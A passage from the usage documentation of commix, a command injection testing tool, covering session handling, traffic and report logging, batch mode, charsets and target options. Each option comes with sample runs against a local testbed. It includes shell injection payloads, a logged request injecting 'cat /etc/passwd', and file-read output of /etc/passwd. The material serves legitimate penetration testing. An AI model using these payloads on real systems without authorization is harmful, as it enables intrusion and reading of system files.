>   is resumed in the place its stored request shows.
> - A command given with `--os-cmd` or typed into the shell, the out-of-band one included, is run afresh every time: neither an answer stored
>   for it nor the characters an interrupted earlier run had read of it are used. The enumeration options
>   (`--hostname`, `--current-user` and the like) still resume, a partly read answer included.
> - Quitting a time-related reading part-way (Ctrl-C, then `q`) keeps the characters read so far, with or without
>   threads; the next run of the same enumeration option goes on from them.
> - The operating system a run worked out is stored with the session and picked up by the next run against the target
>   (`Previous session identified the target operating system as ...`). A server banner's suggestion is not stored, and
>   the stored value is not used with `--os`, `--skip-heuristics`, `--ignore-session` or `--flush-session`.
> - A stored cookie or `POST` body put back because the run was given none is said once, as
>   `Resuming cookie '...' from stored session.`; a long value in it is shortened to its first and last characters,
>   since a session can hold a login.
> - What a resumed finding puts in place for its target - the cookie, body, level, tamper scripts, operating
>   system or web root it was stored with - is given back before the next target of a list (`-m`, a crawl,
>   a sitemap) is tested.
> - A run that reports findings it replayed rather than found says how old the file they came out of
>   is, once that is a week or more. Nothing in such a run was sent to the target, so a finding
>   stored before the application was patched still reads as one; `--flush-session` tests it again
>   and `--ignore-session` leaves what is stored out of the run.
> - A resumed finding replays the payload that was stored, so the values that payload was built
>   around - the document root, the temporary directory, the interpreter and the delay - are the
>   stored ones. Passing a different `--tmp-path`, `--interpreter` or `--time-sec` is reported rather
>   than silently applied; `--flush-session` re-tests with the new values. A different `--web-root` is
>   the one exception: the stored file-based finding is dropped and re-detected fresh against it
>   instead, since replaying the old payload as is would write to both directories at once.
> - A resumed finding is also replayed with the tamper scripts, the whitespace and the command
>   substitution it was confirmed with, rather than ones worked out again from the stored payload. A
>   session written by an earlier version, which does not record them, is replayed as before.
> - A code injection finding is stored with the language it was found in. A later run without `--eval`
>   resumes it in that language, as if `--eval` had named it, for that parameter only. An `--eval` naming
>   another language than the stored one is asked about (`Do you really want to force the evaluated language? [y/N]`):
>   `n`, which `--batch` answers too, resumes the stored language; `y` tests the given one from the start and
>   resumes nothing stored for the parameter. `--eval` on its own, or naming the stored language, asks nothing.
>   A finding stored by an earlier version, which does not record the language, is tested again.
> - A command's output is kept for later runs only when every character of it was read. An answer
>   retrieved one character at a time that came back with characters left unread - an enumeration,
>   `--file-read`, or a command in the boolean or out-of-band shell - is asked for again by the next
>   run rather than served from the session; a time-based or tempfile-based retrieval that was cut
>   short keeps the characters it already has for the next run to continue from.

```bash
python commix.py -s session_data.sqlite
```

**PoC:** a first run against the `classic.php` scenario
stores its findings in the default session file; a second, unrelated run against the same target
picks the stored operating system back up instead of re-probing for it:

```text
[07:54:57] [info] Previous session identified the target operating system as 'Unix-like'.
```

### Flush stored session data
Switch: `--flush-session`

This option deletes all previously stored session data for the target, ensuring that the current scan starts fresh without interference from cached results. Session files in commix store discovered injection points, tested parameters, payload results, and more. 

It can be useful when:
- You suspect the session data is outdated or corrupted
- You want to rerun a scan from scratch with new options
- You’ve updated commix and want to avoid compatibility issues with older session files

By using this option, commix removes the corresponding `.sqlite` file and regenerates it from the beginning of the scan.

> [!NOTE]
> - Use `--flush-session` cautiously, as it clears all stored session data and forces commix to perform fresh scans from scratch.  
> - Use `--ignore-session` instead if you want to temporarily bypass session loading without deleting data.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --flush-session
```

**PoC:** with a stored session already present for this
target, a plain re-run skips straight to the stored finding instead of re-testing; `--flush-session`
discards it first, so the heuristic and detection steps run again from scratch:

```text
[07:55:17] [info] Setting GET parameter 'addr' for tests.
[07:55:17] [info] Performing heuristic (basic) test on the GET parameter 'addr'.
[07:55:17] [info] Testing the results-based classic command injection technique, please wait... (done)
[07:55:17] [info] GET parameter 'addr' appears to be injectable via results-based classic command injection technique.
```

### Ignore stored session data
Switch: `--ignore-session`

This option tells skips loading previously saved session data but does not delete it, allowing temporary fresh scans without losing history. Unlike `--flush-session`, which permanently deletes stored data, `--ignore-session` simply bypasses it for the current run - leaving the session file intact for future use.

It can be useful when:
- You suspect previous session results are outdated or no longer reliable
- You want to test new parameters or techniques without losing historical data
- You need to revalidate a finding without interference from cached results

> [!NOTE]
> - Use `--flush-session` if you want to fully erase session data.
> - Helpful in scenarios where repeat testing is necessary but session data may skew results.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --ignore-session
```

**PoC:** the same target, same stored session as above -
`--ignore-session` also re-runs the full detection rather than reusing the stored finding, but leaves
the session file itself untouched:

```text
[07:55:27] [info] Setting GET parameter 'addr' for tests.
[07:55:27] [info] Performing heuristic (basic) test on the GET parameter 'addr'.
[07:55:27] [info] Testing the results-based classic command injection technique, please wait... (done)
[07:55:27] [info] GET parameter 'addr' appears to be injectable via results-based classic command injection technique.
```

### Log all HTTP traffic into a textual file 
Option: `-t TRAFFIC_FILE`

This option records all raw HTTP traffic - including full request and response data - into the specified file. By preserving complete HTTP exchanges, this log helps validate findings, trace behavior, and document the exploitation process with forensic accuracy. 

It can be useful for:
- Post-exploitation analysis
- Bug bounty or vulnerability disclosure reports
- Keeping a record of what was sent and what came back
- Reproducing exploitation steps during reviews or testing

> [!NOTE]
> - Log files may include sensitive data such as cookies or credentials - store them securely.
> - Combine with `-v` to enhance live debugging while capturing permanent records.
> - Every request the run sends is recorded and numbered as it is counted, the timing samples of the time-related techniques and the `--auth-url` login included.
> - The document `--openapi` reads is written first, as request `#0`: it is not one of the requests sent to the target, so it is not counted.
> - Through an HTTPS tunnel only the request itself is written; the proxy's `CONNECT` is not (with `-v 2` likewise).
> - A redirect the run follows is written as the answer it is, `HTTP redirect [#N] (302):` with its headers and body, under the number of the request it answers; the request it leads to follows under the next number. `--har` holds an entry for it too, and `-v 3` shows it.
> - A request is written as it was sent: its headers, a blank line, then its body line for line - the repeated and blank lines of a multipart body included. `-v 2` shows it the same way.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" -t traffic_log.txt
```

**PoC:** `traffic_log.txt` ends up holding the full
request/response pairs, in the order they were sent:

```text
HTTP request [#1]:
GET /scenarios/regular/GET/classic.php?addr=127.0.0.1&UZXJ=%3Bcat%20/etc/passwd%7C... HTTP/1.1
Host: localhost:8081

HTTP response [#1] (200):
Server: Apache/2.4.7 (Ubuntu)
Content-Type: text/html
```

### Log all HTTP traffic into a HAR file
Option: `--har=HAR`

This option records the same traffic as `-t`, in the HTTP Archive format that proxies, browsers and request runners already read. Where the textual log is written to be read by a person, one exchange after another, this one is written as data: each request commix sent, with its method, URL, headers, body and query, paired with the status, headers, body and timing of the answer it was given.

That makes a run's traffic something the rest of the toolchain can act on rather than transcribe. A HAR file can be imported into an intercepting proxy to replay or edit a request, opened in a browser's network panel, diffed against an earlier run, or filtered with any of the tools that already speak the format - so confirming a finding, or handing one over, does not mean reconstructing the request by hand.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --har=traffic.har
```

**PoC:** the run reports how many requests it logged, and
the HAR file itself holds each one as a structured entry:

```text
[07:57:51] [info] HTTP traffic of 5 requests logged to the HAR file 'traffic.har'.
```
```json
{"method": "GET", "url": "http://localhost:8081/scenarios/regular/GET/classic.php?addr=127.0.0.1&HSZU=...", "status": 200}
```

> [!NOTE]
> - The file is written however the run ends: after its results, and also when it stops early, reaches `--time-limit`, is ended with SIGTERM or is quit from the interrupt menu. It is replaced whole each time, never left half written.

> [!NOTE]
> - The file is written when the run ends, and it holds the payloads that were sent - store it as securely as the textual log.
> - A response body that is not text (an image, or a page in another encoding) is stored base64-encoded, so that what the target returned can still be reproduced from the file.
> - The two headers the HTTP client fills in for itself, `Host` and `Content-Length`, are recorded with the request even though commix does not set them, because a replay needs them.
> - It holds the same requests as `-t`: every one the target received, the timing samples and the `--auth-url` login included.

### Display the estimated time of arrival
Switch: `--eta`

This switch shows a progress bar while the output of a command is being retrieved, along with how much of it is left and how long the rest is expected to take. It is meant for the time-related techniques, where the answer arrives one character at a time and a long retrieval otherwise gives no sign of how far along it is.

> [!NOTE]
> - The estimate is taken from how long the characters retrieved so far have taken, and is eased into rather than jumping, so a single slow character does not swing it.
> - The bar is drawn only where there is a terminal to draw on. Output redirected to a file or a pipe is left clean.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --technique=t --eta
```

**PoC (`--technique=b --os-cmd="id -u"`):** the bar replaces the row of dots, saying how much of the
output is back and how long the rest is expected to take:
```text
50% [==============>               ] 1/2  (ETA 00:00)
100% [==============================] 2/2  (ETA 00:00)
```

### Disable console output truncation
Switch: `--no-truncate`

By default, a long retrieved value is shortened on the console so that a single answer does not fill the screen; the full value is still written to the output files. This switch turns that shortening off and prints what was retrieved in full.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --file-read="/etc/passwd" --no-truncate
```

**PoC:** the switch only changes the line that is
rewritten while a character-by-character retrieval is still in progress - the final `File contents:`
summary this run ends with is written out in full either way, since it is printed once and is not
the line the truncation applies to:

```text
File contents: 'root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
...
mysql:x:102:106:MySQL Server,,,:/nonexistent:/bin/false'
```

### Store run results to a JSON file

Option: `--report-json=REPORT_JSON`

This option writes the results of the run to a JSON file: the targets tested, the injection points identified, the technique and payload behind each finding, the commands executed, and whether a WAF/IPS was met along with the evasion used against it. Unlike the textual log, the output is machine-readable, so it can be consumed by CI pipelines, dashboards, or reporting scripts without parsing terminal text.

Every identified injection point also carries a `curl` command that reproduces it, so the finding can be confirmed, handed over or retested after a fix without running commix again. The same command is written to the textual log. Where the request cannot be reproduced exactly - a body sent chunked, or a cookie that was read live and has since changed - what the command leaves out is stated beside it.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --report-json=results.json
```

The file is written as the run goes rather than once at the end, so it can be read while the run is
still going, and it carries the ending it reached - `running` while it is going, then `completed`,
`time-limit` where [`--time-limit`](https://github.com/commixproject/commix/wiki/Usage#set-time-limit-for-the-scan-to-complete)
ended it, `terminated` where something asked the run to stop, or `failed` where it ended on an
error. What went wrong is kept beside the findings in `errors`, which is what tells a run that could
not reach its target from one that reached it and found nothing - both end with no findings.

**PoC:** the finding, its payload and a ready-to-use
`curl` reproduction all land in the file (one of four findings shown):

```json
{
  "target": "http://localhost:8081/scenarios/regular/GET/classic.php?addr=127.0.0.1",
  "http_method": "GET",
  "started": "2026-10-08 09:37:49",
  "status": "completed",
  "findings": [
    {
      "parameter": "addr",
      "http_method": "GET",
      "technique": "Results-based",
      "type": "Classic command injection",
      "boundary": "';' separator, ' ' whitespace",
      "payload": "ZTJ;echo SXYMBU$((25+99))$(echo SXYMBU)SXYMBU;",
      "reproduce": "curl -i -s --get ... --data-urlencode 'addr=ZTJ;echo SXYMBU$((25+99))$(echo SXYMBU)SXYMBU;' 'http://localhost:8081/scenarios/regular/GET/classic.php'"
    }
  ],
  "finished": "2026-10-08 09:38:09",
  "requests": 65,
  "target_os": "Unix",
  "waf_detected": false,
  "evasion_applied": ""
}
```

A run working through several targets - a list given with `-m`, a crawl, a page of forms, a sitemap,
a request log holding more than one request - keeps one such object per target under `targets`, with
`started`, `status`, `finished` and `requests` standing for the run as a whole.

```json
{
  "targets": [
    {
      "target": "http://localhost:8081/scenarios/regular/GET/classic.php?addr=127.0.0.1",
      "status": "completed",
      "findings": [ ... ]
    },
    {
      "target": "http://localhost:8081/scenarios/regular/GET/blind.php?addr=127.0.0.1",
      "status": "completed",
      "findings": [ ... ]
    }
  ],
  "started": "2026-10-08 09:33:56",
  "status": "completed",
  "finished": "2026-10-08 09:36:21",
  "requests": 145
}
```

### Store findings of every target to a CSV file
Option: `--results-file=RESULTS_FILE`

This option keeps one line per injection point found, in a CSV file that every target tested in a run is appended to: the target URL, the place and the parameter the point was found at, the techniques that answered through it, and what kind of injection each was. Where `--report-json` describes one run in full, this describes many runs in one column layout - which target, where, and how.

A run working through several targets - a list given with `-m`, a crawl, a page of forms, a sitemap, a request log holding more than one request - is given the file whether or not this option names one, since the answer such a run is started for is exactly which of its entries were vulnerable. Left unnamed, it is called after the time the run started and written beside the run's other output. A single target has a log of its own and is not given one.

A row stands for a parameter rather than for a finding, so a parameter reached by more than one technique is one line with the technique letters together, the same letters `--technique` uses. A finding made by a module has no such letter, since a module is not one of the techniques that option chooses between, and is named in words instead.

The file is added to rather than replaced, so the same file can collect the results of several runs - a list of targets today and another tomorrow end up in one sheet, ready to be sorted, filtered or handed over.

```bash
python commix.py -m targets.txt --results-file=findings.csv --batch
```

**PoC:** one line per parameter, with the letters of every technique that answered through it:
```text
Target URL,Place,Parameter,Technique(s),Note(s)
http://localhost:8081/scenarios/regular/GET/classic.php?addr=127.0.0.1,GET,addr,BFRT,Blind command injection; Classic command injection
```

```
Target URL,Place,Parameter,Technique(s),Note(s)
http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1,GET,addr,RT,Blind command injection; Classic command injection
http://commix-testbed/scenarios/regular/GET/blind.php?addr=127.0.0.1,GET,addr,T,Blind command injection
```

### Set time limit for the scan to complete
Option: `--time-limit=SECONDS`

This option sets a hard time limit for how long commix is allowed to run, specified in seconds. Once the specified duration is reached, commix will forcibly stop the scan - regardless of its current progress. It is particularly useful in automated environments (e.g., CI/CD pipelines), where it's critical to prevent long-running scans from delaying or blocking build processes.

> [!NOTE]
> - Use this to enforce predictable scan durations during scheduled assessments or integration testing.
> - Combine with `--delay` or `--technique` to better manage the scan's depth and performance within the time limit.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --time-limit=1800
```

**PoC (with `--time-limit=3` to keep the demonstration
short):** the run is cut off as soon as the limit is reached, rather than at the next natural
stopping point:

```text
[07:59:46] [info] Testing connection to the target URL.
[07:59:49] [critical] Reached the specified time limit of 3.0 second(s).
```

> [!NOTE]
> - Reaching the limit always ends the run with "Reached the specified time limit of N second(s).", and what was found until then is written to the report.

### Act in non-interactive mode
Switch: `--batch`

This option runs commix in fully non-interactive mode, automatically selecting default responses to any prompts or confirmations during the scan. It is ideal for automation, scripting, and headless environments where manual input is unavailable or impractical. Using this option enables smooth, unattended execution of scans - making commix suitable for integration into automated testing pipelines, scheduled jobs, or batch operations.

> [!NOTE]
> - Be aware that some decisions will default automatically, which may affect scan behavior.
> - Combine with logging or verbose options to capture details during unattended runs.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --batch 
```

**PoC:** run without `--batch` against a list of targets
(see `-m` below) and every decision point - which target to test, whether to keep testing others,
whether to exploit a finding - stops to ask; with `--batch`, each is auto-answered with its bracketed
default and the run never blocks on input:

```text
[1/2] URL - GET http://localhost:8081/scenarios/regular/GET/classic.php?addr=127.0.0.1
Do you want to use URL #1 for testing? [Y/n] Y
GET parameter 'addr' is vulnerable. Do you want to keep testing the others (if any)? [y/N] N
Do you want to exploit this injection point? [Y/n] Y
```

### Skip heuristic detection during the scan
Switch: `--skip-heuristics`

This option disables heuristic detection during the scan, which can speed up the process but might cause some vulnerabilities to be overlooked. It is particularly useful when you want to manually specify parameters or focus on very specific behaviors, enabling more targeted and efficient testing.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --skip-heuristics
```

> [!NOTE]
> - Skipping the heuristic does not settle the operating system. Where nothing else has (`--os`), the
>   question "Do you recognize the target's operating system?" is asked in its place; answering "no"
>   (the `--batch` default) tests both shells.

**PoC:** the "Performing heuristic (basic) test" step
that a plain run always shows first is absent, and the operating system question takes its place
before detection goes to the technique itself:

```text
[19:16:52] [info] Setting GET parameter 'addr' for tests.
[19:16:52] [warning] Unable to fingerprint the target operating system. The server banner suggests 'Unix-like', which says what answers HTTP and not which shell the command runs in.
Do you recognize the target's operating system? [(N)o/(u)nix-like/(w)indows/(q)uit] N
[19:16:52] [info] Testing the results-based classic command injection technique, please wait... (done)
[19:17:02] [info] GET parameter 'addr' appears to be injectable via results-based classic command injection technique.
```

### Force specific codec on each request
Option: `--codec=CODEC`

This option forces commix to use a specific codec (i.e. character encoding) when sending HTTP requests. It is particularly useful when targeting applications that utilize non-standard or legacy encodings, ensuring payloads are correctly encoded and interpreted by the server.

> [!NOTE]
> - Without this option, commix reads a page in the character encoding that page declares for itself,
>   so a target that answers in a legacy encoding is read correctly without being told to.
> - A declared encoding is only a claim, and it is acted on only where being wrong about it costs
>   nothing but the accented characters. A page claiming one of the wide encodings (e.g. `UTF-16`)
>   while serving something else would be read as gibberish, so those are left alone.
> - This option outranks whatever the page declares, for a target whose declaration is wrong.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --codec="utf-8"
```

### Specify custom set of characters
Option: `--charset=CHARSET`

The blind techniques read a command's output one byte at a time, each byte found by halving what it
could still be until one candidate is left. This option says what it could be. Left unset that is
every printable character; told that the output is a number, a hash, or anything else drawn from a
handful of characters, each byte takes fewer halvings - and a halving not made is a request not
sent.

It applies to the boolean-based and the time-related techniques alike, which are the ones that go
looking for a byte at all. The results-based technique reads the output straight off the page and
has nothing to search.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --charset="0123456789abcdef"
```

**PoC (`--technique=b`):** the same output comes back
either way, for fewer requests - and the saving holds whether or not the characters given sit next
to one another:

| `--os-cmd` | without `--charset` | with `--charset` | |
|---|---|---|---|
| `echo 12345678901234567890` | 239 | **174** | `--charset="0123456789"` |
| `echo deadbeefdeadbeefdead` | 258 | **211** | `--charset="0123456789abcdef"` |

> [!NOTE]
> - A character the output turns out to hold but the charset left out is still searched for, the
long way, rather than given up on - so a charset that accounts for most of the output costs only
the characters it missed. That holds for a character sitting between the charset's own, in a gap it
skipped over. One sitting outside the span the charset covers is not reached, below it (a space,
below every character of `"0123456789abcdef"`) or above it alike, and comes back as `?` with a word
about the charset beside the retrieved output - the search asks whether the byte is at least some
ordinal, so a byte above the charset answers yes to all of them and settles on the charset's last
character, which is asked for by name before it is believed and reported unread where it does not
hold. Without `--charset` the pool is commix's own, and a byte above it is looked for in the rest
of the range a byte can be, so output that is not ASCII is still read.
> - It is a statement about what the output is made of, not a filter applied to it.

### Check internet access before scanning
Switch: `--check-internet`

This option verifies whether the system has an active internet connection before starting a scan. It is primarily used to ensure that dependencies, update checks, or external integrations can function properly during the assessment.

```bash
python commix.py --check-internet
```

```text
[info] Checking for internet connection.
```

### Predefine answers to interactive questions
Option: `--answers=ANSWERS`

This option enables automation by predefining responses to commix’s interactive prompts. It allows you to control decision points during the scan - such as whether to follow redirects, apply specific techniques, or proceed with detected injection points - without requiring manual input. This is especially useful for scripting, batch scanning, or CI/CD integrations.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --answers="quit=N,follow=N"
```

Under `--batch` it is also the one way to say yes to a question whose default is no. The
results-based question about whitespace, for instance, is not even reached in a batch run unless it
is answered by name: `--answers="preserve whitespace=y"`.

**PoC (`-m targets.txt` with
`--answers="the others=N,exploit=N"` so it matches this run's actual prompt wording):** the
"Do you want to exploit this injection point?" question, whose bracketed default is `Y`, is
answered `N` instead, without ever blocking for input:

```text
GET parameter 'addr' is vulnerable. Do you want to keep testing the others (if any)? [y/N] N
Do you want to exploit this injection point? [Y/n] N
```

> [!NOTE]
> - An item without `=` continues the answer before it, so an answer can hold a comma (`--answers="custom directories=/a,/b"`).

### Abort data retrieval on empty results
Switch: `--abort-on-empty`

This option stops retrieving an execution output as soon as it turns out to be empty, instead of probing for the remaining characters. On time-related techniques every character costs several requests, so aborting early avoids spending them on output that is not there.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --abort-on-empty
```

**PoC (`--technique=t --os-cmd="echo -n"` so the command
itself returns nothing):** rather than probing further, the empty result is reported and retrieval
stops there:

```text
[08:20:19] [critical] The 'echo -n' command produced no output on the target.
[08:20:19] [error] Execution of the 'echo -n' command did not return any output.
```

### Parse shell and interpreter errors from the response
Switch: `--parse-errors`

A target that hands the value to a shell, or evaluates it as code, and then shows what came back will sometimes show what the shell or the interpreter thought of it: `sh: 1: whoami;: not found`, a syntax error naming the token it stopped at, `'whoami' is not recognized as an internal or external command`, or the `Parse error` PHP printed instead of running anything. This switch reads those out of each response and prints them as they are seen, each distinct message once rather than once per request.

What makes them worth reading is not the text but what it proves. Neither a shell nor an interpreter complains about something it was never given, so a page saying any of this has taken what it was sent and failed to make sense of it - which is a different answer from a parameter that never reached either, and the two are otherwise indistinguishable from the outside. A run that ends without a finding says so on its own where errors like these were seen, whether or not this switch was given; the switch is what shows their wording, which is usually enough to say which separator or quoting the payload needed.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --parse-errors
```

### Save options to a configuration INI file
Option: `--save=SAVE_CONFIG`

This option writes the options the run was given to an INI file, grouped into the same sections the help lists them under. With 150-odd options to choose from, the set that suits a particular target, engagement or pipeline is worth keeping rather than reassembling on the command line each time.

The file is written once the command line has been checked over, so a profile is never made out of one that would not have run.

```bash
python commix.py \
  --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" \
  --level=3 --technique=RT --random-agent --save=profile.ini
```

**PoC:** the file is written under the same group headings `-hh` uses, every option under the one it belongs to:
```text
[General]
batch = True
...
[Target]
url = http://localhost:8081/scenarios/regular/GET/classic.php?addr=127.0.0.1
...
[Request]
```

**PoC:** the options given on the command line, plus every
other option at its default, are written out grouped by section:

```ini
[General]
batch = True
flush_session = True

[Request]
random_agent = True

[Injection]
tech = r

[Detection]
level = 3
```

### Load options from a configuration INI file
Option: `-c CONFIG_FILE`

This option reads back a file written by `--save` and runs with what it holds. Anything also given on the command line wins over the file, which is what lets a profile stand for the settled part of a run while the target, or whatever else is being varied, is still given directly.

```bash
python commix.py -c profile.ini --url="http://commix-testbed/scenarios/regular/GET/blind.php?addr=127.0.0.1"
```

**PoC:** loading the profile saved above carries its
`--random-agent` and `--level=3` back in, without either being given again on this command line -
a random `User-Agent` is fetched, and, because of the level, the header itself is tested too:

```text
[08:00:02] [info] The fetched random HTTP User-Agent header value is 'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:122.0) Gecko/20100101 Firefox/122.0'.
[08:00:17] [info] Setting User-Agent HTTP Header for tests.
```

> [!NOTE]
> - The file is an ordinary INI file and can be written or edited by hand; an option name it carries that this version does not have is reported and ignored, rather than ending the run.
> - A value that is merely the option's own default carries nothing, so editing a profile down to the few lines that matter is enough.
> - A value given on the command line wins even where it is the option's default: `--delay=0` overrides a profile's `delay = 2`.
> - The file is read as UTF-8, as `--save` writes it, with or without a byte-order mark; one in another encoding is refused with "Unable to read the configuration file".

> **Note**: Most applications never show them. A command run through `exec()` or `shell_exec()` gives back what it printed on standard output, while the shell's diagnostics go to the server's error log - so these messages reach the page only where the application redirects them into its output, or where the language itself reports the failure.

---

# Target options

Target options specify the URL or application entry point for testing, including parameters to test, HTTP methods, and ways to define injection points explicitly. They also include options for specifying data to be sent to the server, such as POST data or HTTP headers.

### Target URL
Option: `-u URL`, `--url=URL`

This option is the main entry point for commix to begin injection testing. You must specify a URL that includes parameters potentially vulnerable to command injection. It supports both HTTP and HTTPS URLs. This option is mandatory unless the target is defined through alternative methods such as log files or bulk input files.

> [!NOTE]
> - A fragment (e.g. `#section`) is ignored, with a warning, since it never leaves the browser and a payload placed after it would not reach the target.
> - A URL given without a scheme is read as an HTTP one (i.e. `commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1` is read as `http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1`), unless it names port 443, which is read as HTTPS.
> - Where the address carries its values in the path rather than in a query (REST-style, e.g. `/api/ping/127.0.0.1`), placing the `*` injection marker in the path tests that spot: after a value (`/api/ping/127.0.0.1*`, the value kept in front of the payload) or as a whole segment (`/do/cmd/*`). Each marker in the path is a place of its own, reported as `#1`, `#2` in the order they appear; a query beside it is tested as usual (with its own markers, if it carries any). Every place marked with `*` is tested, as any marked value is; with `INJECT_HERE` written in its place, `-p` picks among them (e.g. `-p '#2'`).
> - The path is sent as it was typed (e.g. `/api;v=1/ping/127.0.0.1*` keeps its `;` and `=`): only a space, a control character or a non-ASCII one is percent-encoded. The payload placed in it is encoded on its own, as in a query, and sent unencoded with `--skip-urlencode`.
> - A slash (`/`) does not reach a path segment as one: written as it is it ends the segment, and written as `%2F` it is refused by a default Apache (`404`). A command that contains one (e.g. `cat /etc/passwd`) therefore needs `--tamper=slash2env` at a path injection point.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1"
```

**PoC:** the `addr` parameter is confirmed injectable via
all four techniques:

```text
Identified the following injection point(s) with a total of 63 HTTP(S) requests:
Parameter: addr (GET)
 * Technique: Results-based
 * Type: Classic command injection
 * Payload: 127.0.0.1;echo ZOPOAQ$((74+97))$(echo ZOPOAQ)ZOPOAQ;

 * Technique: Boolean-based
 * Type: Blind command injection
 * Payload: 127.0.0.1;VURP=$(echo HCYNZS);if [ ${#VURP} -eq 6 ];then echo QWHKWV;fi;

 * Technique: Time-based
 * Type: Blind command injection
 * Payload: 127.0.0.1;VURP=$(echo QDGNVH);VURP1=${#VURP};sleep $((5*(6==$VURP1)));

 * Technique: File-based
 * Type: Blind command injection
 * Payload: 127.0.0.1;echo ANNHDX >/var/www/commix-testbed.com/public_html/ANNHDX.txt;
```

> [!NOTE]
> - A value that carries more than one `*` marker (e.g. `?a=*x*`) is tested once per marker, each place named after its parameter and position (`a#1`, `a#2`), the way markers in the path are named `#1`, `#2`.
> - When the request also carries values that are not marked, commix asks, once the marked places are done, whether to test those too. Answering `Y` (the `--batch` default) tests them as it would without a marker - all of them, or those `-p` names.

### Reload target URL (on each request)
Switch: `--url-reload`

This option helps when the application state changes after each injection attempt, ensuring that commix works with a fresh session or page state every time. It is especially useful for applications that reset parameters or session data on each request, maintaining consistent testing conditions.

```bash
python commix.py --url="http://commix-testbed/scenarios/stateful/url_reload.php" --data="addr=127.0.0.1" --url-reload
```

> [!NOTE]
> Each reload comes 5 seconds after the payload, or after the delay where that is longer: a `--time-sec` above 5, or the doubled delay `--tor` and `--unstable` set, makes every reload wait that long.

### Parse target(s) from proxy log file
Option: `-l LOGFILE`

This option allows scanning multiple URLs gathered from a proxy log without manually specifying them individually. The log file should contain standard HTTP requests intercepted during a proxy session, enabling automated batch testing of all captured targets.

A textual export (entries delimited by rows of `=`), an XML history (requests stored base64-encoded), and a HAR export (JSON, the format `--har` itself writes a run's traffic to) are all recognized. Every request found is tested in turn, carrying its own method, headers, cookies and body. The responses recorded beside the requests are ignored, as are requests for static files, and requests reaching the same endpoint with the same parameters are tested once.

Use `--scope` to keep only the targets that are within scope of the assessment.

```bash
python commix.py -l proxy.log
```

**PoC (with a hand-built log of two `======`-delimited
requests, one against the testbed and one against an unrelated host to also show a target the
proxy visited elsewhere):** each request is parsed out and tested in turn:

```text
[08:09:46] [info] Parsing target using the 'proxy.log' file.
[08:09:46] [info] Found a total of 2 targets in the provided file.
[1/2] URL - GET http://localhost:8081/scenarios/regular/GET/classic.php?addr=127.0.0.1
[08:09:55] [info] GET parameter 'addr' appears to be injectable via results-based classic command injection technique.
[2/2] URL - GET http://www.out-of-scope-example.com/scenarios/regular/GET/blind.php?addr=127.0.0.1
[08:09:55] [critical] URL Error: [Errno 8] nodename nor servname provided, or not known
```

**PoC (a HAR file instead - here, one written by a prior run's own `--har`):** read back the same way:

```bash
python commix.py -l run.har
```

```text
[info] Parsing target using the 'run.har' file.
[info] GET parameter 'addr' appears to be injectable via results-based classic command injection technique.
```

> [!NOTE]
> - A HAR entry whose form is given as `postData.params` only is sent with that form as its body; a multipart body given that way cannot be rebuilt, and commix says so.

### Load multiple targets enlisted in a file
Option: `-m BULKFILE`

This option makes commix scan each URL sequentially, making it ideal for bulk testing or automation across multiple targets. It saves time by running scans against several endpoints automatically, without requiring manual input for each one.

```bash
python commix.py -m targets.txt
```

**PoC (`targets.txt` holding the `classic.php` and
`blind.php` GET scenarios):** both are tested in turn, the first found injectable, the second
correctly reported as not (a plain `--technique=r` run cannot reach `blind.php`'s boolean-only
point):

```text
[08:10:06] [info] Found a total of 2 targets.
[1/2] URL - GET http://localhost:8081/scenarios/regular/GET/classic.php?addr=127.0.0.1
[08:10:15] [info] GET parameter 'addr' appears to be injectable via results-based classic command injection technique.
[2/2] URL - GET http://localhost:8081/scenarios/regular/GET/blind.php?addr=127.0.0.1
[08:10:27] [warning] GET parameter 'addr' does not seem to be injectable.
```

> [!NOTE]
> Where a run has more than one target to get through - a list given here, a crawl, a page of forms, a sitemap, or a request log holding several requests - each injection point found is reported and then asked about before anything is done with it:
>
> ```
> Do you want to exploit this injection point? [Y/n]
> ```
>
> Answering no leaves the finding recorded - in the log, in the CSV that such a run keeps, and in a `--report-json` report - and moves on to the next target without opening a shell, running `--os-cmd` or enumerating anything. It is asked only where there is another target waiting; a run pointed at one target does not stop to ask about it.

### Load HTTP request from a file
Option: `-r REQUESTFILE`

This option is useful for complex requests that cannot be easily specified on the command line, such as those with custom headers, cookies, or POST data. The request file must contain the full raw HTTP request exactly as it is sent to the server, allowing precise replay and testing.

A file holding more than one request is also accepted, in which case every request it describes is tested in turn, exactly as with `-l`.

> [!NOTE]
> A `multipart/form-data` body in a file holding a single request is sent with the line endings the file is written with, so a body captured with `CRLF` keeps them in every part. Other bodies are read as before.
>
> A request line naming a path (`GET /page?back=http://host/home`) is sent to the host its `Host` line names, also where that address appears in the query; a line naming a full URL is sent to that URL as written. A HAR entry is read the same way.

